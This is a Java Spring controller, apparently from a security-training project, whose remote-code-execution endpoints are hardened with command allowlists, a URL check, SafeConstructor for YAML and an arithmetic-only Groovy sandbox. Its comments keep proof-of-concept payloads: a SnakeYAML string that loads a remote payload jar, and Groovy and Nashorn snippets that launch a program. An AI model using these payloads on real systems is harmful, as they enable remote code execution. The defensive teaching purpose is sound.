package org.joychou.controller;

import groovy.lang.GroovyShell;
import jdk.nashorn.api.scripting.NashornScriptEngineFactory;
import lombok.extern.slf4j.Slf4j;
import org.codehaus.groovy.ast.expr.BinaryExpression;
import org.codehaus.groovy.ast.expr.ConstantExpression;
import org.codehaus.groovy.ast.expr.Expression;
import org.codehaus.groovy.ast.expr.UnaryMinusExpression;
import org.codehaus.groovy.ast.expr.UnaryPlusExpression;
import org.codehaus.groovy.ast.stmt.BlockStatement;
import org.codehaus.groovy.ast.stmt.ExpressionStatement;
import org.codehaus.groovy.ast.stmt.ReturnStatement;
import org.codehaus.groovy.ast.stmt.Statement;
import org.codehaus.groovy.control.CompilerConfiguration;
import org.codehaus.groovy.control.customizers.SecureASTCustomizer;
import org.codehaus.groovy.syntax.Types;
import org.joychou.security.SecurityUtil;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestMapping;
import org.springframework.web.bind.annotation.RestController;
import org.springframework.web.util.HtmlUtils;
import org.yaml.snakeyaml.Yaml;
import org.yaml.snakeyaml.constructor.SafeConstructor;

import javax.script.Bindings;
import javax.script.ScriptContext;
import javax.script.ScriptEngine;
import java.io.BufferedInputStream;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.sql.DriverManager;
import java.util.Arrays;
import java.util.HashSet;
import java.util.Set;
import java.util.regex.Pattern;


/**
 * Java code execute
 *
 * @author JoyChou @ 2018-05-24
 */
@Slf4j
@RestController
@RequestMapping("/rce")
public class Rce {

    /** Only these read-only programs may be started by the command endpoints. */
    private static final Set<String> ALLOWED_COMMANDS = new HashSet<>(
            Arrays.asList("whoami", "id", "date", "hostname", "uname", "pwd", "uptime"));

    /** Groovy endpoint accepts plain arithmetic expressions only. */
    private static final Pattern ARITHMETIC_PATTERN = Pattern.compile("^[0-9+\\-*/%().\\s]+$");

    /**
     * Split the request value into argv (no shell) and check it against the command allowlist.
     * Every argument must also pass SecurityUtil.cmdFilter.
     *
     * @return argv, or null if the command is not allowed
     */
    private static String[] toSafeArgv(String cmd) {
        if (cmd == null || cmd.trim().isEmpty()) {
            return null;
        }
        String[] argv = cmd.trim().split("\\s+");
        if (!ALLOWED_COMMANDS.contains(argv[0])) {
            return null;
        }
        for (String arg : argv) {
            if (SecurityUtil.cmdFilter(arg) == null) {
                return null;
            }
        }
        return argv;
    }

    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        String[] argv = toSafeArgv(cmd);
        if (argv == null) {
            return "Bad boy. I got u.";
        }

        try {
            Process p = run.exec(argv);
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }

            if (p.waitFor() != 0) {
                if (p.exitValue() == 1)
                    return "Command exec failed!!";
            }

            inBr.close();
            in.close();
        } catch (Exception e) {
            return e.toString();
        }
        return sb.toString();
    }


    /**
     * <a href="http://localhost:8080/rce/ProcessBuilder?cmd=whoami">POC</a>
     */
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        String[] arrCmd = toSafeArgv(cmd);
        if (arrCmd == null) {
            return "Bad boy. I got u.";
        }

        try {
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
            BufferedInputStream in = new BufferedInputStream(p.getInputStream());
            BufferedReader inBr = new BufferedReader(new InputStreamReader(in));
            String tmpStr;

            while ((tmpStr = inBr.readLine()) != null) {
                sb.append(tmpStr);
            }
        } catch (Exception e) {
            return HtmlUtils.htmlEscape(e.toString());
        }

        return HtmlUtils.htmlEscape(sb.toString());
    }


    /**
     * http://localhost:8080/rce/jscmd?jsurl=http://xx.yy/zz.js
     *
     * curl http://xx.yy/zz.js
     * var a = mainOutput(); function mainOutput() { var x=java.lang.Runtime.getRuntime().exec("open -a Calculator");}
     *
     * @param jsurl js url
     */
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // Only load scripts from allowlisted domains (url_safe_domain.xml).
        String safeUrl = SecurityUtil.checkURL(jsurl);
        if (safeUrl == null) {
            throw new IllegalArgumentException("Illegal jsurl");
        }
        // js nashorn javascript ecmascript. --no-java blocks access to Java classes from the script.
        ScriptEngine engine = new NashornScriptEngineFactory().getScriptEngine("--no-java");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        // Pass the URL as data instead of concatenating it into the script source.
        bindings.put("jsurl", safeUrl);
        engine.eval("load(jsurl)", bindings);
    }


    /**
     * http://localhost:8080/rce/vuln/yarm?content=!!javax.script.ScriptEngineManager%20[!!java.net.URLClassLoader%20[[!!java.net.URL%20[%22http://test.joychou.org:8086/yaml-payload.jar%22]]]]
     * yaml-payload.jar: https://github.com/artsploit/yaml-payload
     *
     * @param content payloads
     */
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        // SafeConstructor only builds standard YAML types; no arbitrary class instantiation.
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    @GetMapping("/sec/yarm")
    public void secYarm(String content) {
        Yaml y = new Yaml(new SafeConstructor());
        y.load(content);
    }

    /**
     * http://localhost:8080/rce/groovy?content="open -a Calculator".execute()
     * @param content groovy shell
     */
    @GetMapping("groovy")
    public void groovyshell(String content) {
        // Only plain arithmetic expressions are accepted.
        if (content == null || !ARITHMETIC_PATTERN.matcher(content).matches()) {
            throw new IllegalArgumentException("Illegal groovy content");
        }

        // Defense in depth: the compiler only accepts constants and arithmetic operators.
        SecureASTCustomizer customizer = new SecureASTCustomizer();
        customizer.addStatementCheckers(new SecureASTCustomizer.StatementChecker() {
            @Override
            public boolean isAuthorized(Statement statement) {
                return statement instanceof BlockStatement
                        || statement instanceof ExpressionStatement
                        || statement instanceof ReturnStatement;
            }
        });
        customizer.addExpressionCheckers(new SecureASTCustomizer.ExpressionChecker() {
            @Override
            public boolean isAuthorized(Expression expression) {
                if (expression instanceof BinaryExpression) {
                    int op = ((BinaryExpression) expression).getOperation().getType();
                    return op == Types.PLUS || op == Types.MINUS || op == Types.MULTIPLY
                            || op == Types.DIVIDE || op == Types.MOD;
                }
                return expression instanceof ConstantExpression
                        || expression instanceof UnaryMinusExpression
                        || expression instanceof UnaryPlusExpression;
            }
        });
        CompilerConfiguration config = new CompilerConfiguration();
        config.addCompilationCustomizers(customizer);

        GroovyShell groovyShell = new GroovyShell(config);
        groovyShell.evaluate(content);
    }



    public static void main(String[] args) throws Exception{
        Runtime.getRuntime().exec("touch /tmp/x");
    }
}

